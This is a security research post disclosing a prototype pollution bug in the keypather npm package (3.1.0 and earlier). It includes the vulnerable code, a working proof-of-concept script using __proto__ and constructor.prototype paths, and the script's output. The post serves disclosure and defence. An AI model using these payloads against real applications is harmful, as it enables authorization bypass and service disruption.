---
title: 'Prototype Pollution in keypather (GHSA-jcmq-gm6w-m388)'
description: 'How set() in the keypather npm package let a keypath write to Object.prototype'
pubDate: 'Dec 29 2026'
tags: ['security-research', 'web', 'prototype-pollution', 'nodejs']
---

## The project, and why I looked at it

[keypather](https://github.com/tjmehta/keypather) is a small npm package by Tejesh Mehta. It gets or sets a deep value using a string path such as `a.b.c`, with both dot and bracket notation.

I was searching npm for libraries that turn a string into a property path. This pattern has caused prototype pollution before, for example in `lodash`, `set-value` (CVE-2019-10747) and `dot-prop` (CVE-2020-8116). keypather stood out for three reasons:

- its `set` function writes to whatever path it is given
- it had around 33,000 weekly downloads
- I found no existing advisory for it

So I opened the source to see whether it blocked `__proto__`. It didn't. I reported the bug. The advisory was published on December 27, 2026, and credits six people who reported it independently, including me.

| | |
|---|---|
| Severity | High (CVSS 8.1) |
| Affected | 3.1.0 and earlier |
| Fixed in | 3.2.0 |
| Type | CWE-1321, prototype pollution |

## The bug

`set` splits the path into keys and walks the object one key at a time. In 3.1.0 it did not filter any key name, so `__proto__` was treated like a normal property:

```js
const set = require('keypather/set')

set({}, '__proto__.polluted', true)

console.log({}.polluted) // true
```

The first step, `__proto__`, moves from your empty object to `Object.prototype`. The second step writes on it. From then on, every plain object in the process inherits `polluted`.

`constructor.prototype.polluted` reaches the same place. `expand` had the same flaw through object keys, and `del` could remove built-in methods.

## The vulnerable code

This is `lib/operations/set.js` in 3.1.0, with the debug and bookkeeping lines removed:

```js
if (exists(obj)) {
  obj = typeConversionCheck(obj, key, state, opts)
  // no check on `key` here

  if (isLastKey(state)) {
    obj[key] = state.val          // the write
  } else if (!exists(obj[key]) && opts.force) {
    obj[key] = {}
  }

  return obj[key]                 // becomes `obj` for the next key
}
```

For `__proto__`, `obj[key]` already exists: it is `Object.prototype`. The function returns it, and the next key is written there.

## Proof of concept

```bash
mkdir kp-poc && cd kp-poc
npm init -y
npm install keypather@3.1.0
```

Save as `poc.js`:

```js
const set = require('keypather/set')
const expand = require('keypather/expand')

function check (label, fn, key) {
  fn()
  const polluted = ({})[key] !== undefined
  console.log(`${label.padEnd(40)} ${polluted ? 'POLLUTED' : 'not polluted'}`)
  delete Object.prototype[key]
}

check("set({}, '__proto__.a', true)", () => set({}, '__proto__.a', true), 'a')
check("set({}, 'constructor.prototype.b', true)", () => set({}, 'constructor.prototype.b', true), 'b')
check("set({}, '[\"__proto__\"][\"c\"]', true)", () => set({}, '["__proto__"]["c"]', true), 'c')
check("expand({ '__proto__.d': true })", () => expand({ '__proto__.d': true }), 'd')
```

Output of `node poc.js`:

```text
set({}, '__proto__.a', true)             POLLUTED
set({}, 'constructor.prototype.b', true) POLLUTED
set({}, '["__proto__"]["c"]', true)      POLLUTED
expand({ '__proto__.d': true })          POLLUTED
```

## Impact

An application is exposed only if user input controls the path given to `set` or `del`, or the keys given to `expand`. In that case an attacker could:

- crash requests by overwriting built-ins such as `toString`
- bypass checks that read flags from plain objects, such as `user.isAdmin`
- possibly reach code execution through a gadget elsewhere in the application (not demonstrated)

## The fix

Upgrade to 3.2.0. `set`, `del` and `expand` now throw on a `__proto__` key, on a `prototype` key of a function, and on paths that go through an inherited value.

There is an `allowPrototypeKeys` option that turns these checks off. Never use it with untrusted input. Versions 1.x and 2.x have no fix.

## Takeaway

If a library turns a string into a property path, test it with `__proto__` and `constructor.prototype`. If you write one, block those paths.

Advisory: https://github.com/tjmehta/keypather/security/advisories/GHSA-jcmq-gm6w-m388

> Simple bug, I know. But `__proto__` doesn't care how simple it is, so take care of it before it takes care of your `Object`. 🙂

This bug was found with AI assistance.
